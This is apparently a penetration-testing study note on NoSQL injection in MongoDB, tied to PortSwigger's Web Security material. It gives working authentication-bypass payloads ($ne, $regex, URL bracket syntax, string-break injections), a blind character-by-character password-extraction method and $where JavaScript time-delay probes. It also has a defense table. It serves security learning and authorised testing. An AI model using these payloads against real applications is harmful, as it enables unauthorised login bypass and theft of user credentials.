# 🍃 NoSQL Injection
> 🏛️ [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]

> [!TLDR]
> **WHEN:** User input reaches a NoSQL query (MongoDB especially) without sanitization — as operator injection or JS injection.
>
> **FLOW:** DETECT (`'`, `{"$ne":...}`) → SYNTAX vs OPERATOR → BYPASS AUTH / EXTRACT → BLIND via `$regex`
>
> **PRIMARY CHECKS:** `admin'||'1'=='1` · `{"username":{"$ne":null}}` · `{"$where":"sleep(5000)"}`
>
> **GOAL:** Bypass authentication, extract data, or run JS in the DB context.

---

## 🎯 OBJECTIVE

NoSQL (Mongo) doesn't use SQL, so classic SQLi doesn't apply — but if the app builds a query object from user input, you can inject **query operators** (`$ne`, `$gt`, `$regex`, `$where`). The two flavours: **syntax injection** (break the query string) and **operator injection** (smuggle a JSON operator where the app expected a plain value).

---

# 🔎 01 — DETECTION

> [!CHECK]
> Syntax probe (breaks a JS/string query) and operator probe (changes logic).

```text
# Syntax (look for errors / changed behaviour)
'            "            \            ;            '"`{
'||'1'=='1

# Operator — send JSON instead of a string value
{"username":{"$ne":null},"password":{"$ne":null}}
```

---

# 💥 02 — EXPLOITATION

## Auth bypass — operator injection (JSON body)
```json
{"username":"admin","password":{"$ne":"x"}}
{"username":{"$ne":null},"password":{"$ne":null}}
{"username":{"$regex":"^admin"},"password":{"$ne":null}}
```

## Auth bypass — in URL params (operator via bracket syntax)
```text
username[$ne]=x&password[$ne]=x
username[$regex]=^admin&password[$ne]=x
```

## Auth bypass — syntax injection (string-built query)
```text
admin'||'1'=='1
admin'||1==1//
admin'||1==1%00
```

## Blind data extraction via `$regex`
> [!WHEN]
> No data returned, but login succeeds/fails based on your condition — brute-force the password char by char.
```text
username=admin&password[$regex]=^a      (fail)
username=admin&password[$regex]=^s      (success → first char is 's')
username=admin&password[$regex]=^se     ...continue
```

## JavaScript injection (`$where`)
```json
{"$where":"this.password.match(/^a/)"}
{"$where":"sleep(5000)"}          // time-based blind confirmation
```

> [!TIP]
> **NoSQLMap** and Burp Intruder with a `$regex` character wordlist automate the blind extraction grind.

---

# 🧪 03 — VERIFICATION

> [!SUCCESS]
> `{"$ne":null}` logs you in without a valid password, `$regex` reliably flips success/failure per character, or `{"$where":"sleep(5000)"}` delays the response ~5s.

---

# 🛡️ 04 — DEFENSE

| Control | Why |
|---|---|
| Cast input to expected type | A password must be a **string**, never an object → kills `$ne` |
| Reject keys starting with `$`/`.` | Sanitize operator smuggling (e.g. `mongo-sanitize`) |
| Disable server-side JS | Turn off `$where`/`mapReduce` JS execution |
| Parameterized driver APIs | Don't build query objects by string concat |

---

# ⚡ 05 — QUICK REFERENCE

| Goal | Payload |
|---|---|
| Operator bypass (JSON) | `{"username":{"$ne":null},"password":{"$ne":null}}` |
| Operator bypass (URL) | `username[$ne]=x&password[$ne]=x` |
| Target known user | `{"username":{"$regex":"^admin"}, ...}` |
| Syntax bypass | `admin'||'1'=='1` |
| Blind extract | `password[$regex]=^s` (iterate) |
| JS time blind | `{"$where":"sleep(5000)"}` |

---

# 🧠 06 — MUST REMEMBER

> [!ABSTRACT]
> **The core trick is sending an object where the app expected a string.** `{"$ne":null}` means "not equal to null" → always true → auth bypass. In URLs, `param[$ne]=x` achieves the same. When nothing is returned, `$regex` turns a login into an oracle you brute-force one character at a time. Type-casting input to a string is the single fix that kills most NoSQLi.

---

# 🧰 OPERATOR ARSENAL

### Operator bank (JSON body / URL)
```json
{"$ne":null}   {"$gt":""}   {"$regex":"^a"}   {"$exists":true}   {"$nin":[""]}
{"$where":"this.pwd.match(/^a/)"}        {"$where":"sleep(3000)"}
{"username":{"$regex":"admin"},"password":{"$ne":1}}
```
```text
username[$ne]=1&password[$ne]=1
username[$regex]=admin&password[$regex]=^.{0,30}$
```
### Blind extraction (Burp Intruder / script)
```text
# iterate charset per position
password[$regex]=^a      password[$regex]=^ab      ...
# length first
password[$regex]=^.{8}$   (true?) → then brute each char
```
### Tooling
```bash
nosqlmap   # interactive; or Burp Intruder cluster-bomb over ^<char>
```

# ✅ ENGAGEMENT CHECKLIST
> [!CHECK]
> - [ ] Tried operator injection (JSON object + URL bracket form)
> - [ ] Tried syntax injection (`'`, `||`, `//`, `%00`)
> - [ ] Auth-bypass with `$ne`/`$gt`; targeted user with `$regex:^admin`
> - [ ] Blind extract via `$regex` oracle; confirmed with `$where sleep`
> - [ ] Checked whether input is type-cast to string server-side

---
> [!INFO] 🗂️ Navigation
> 🏛️ Home → [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]
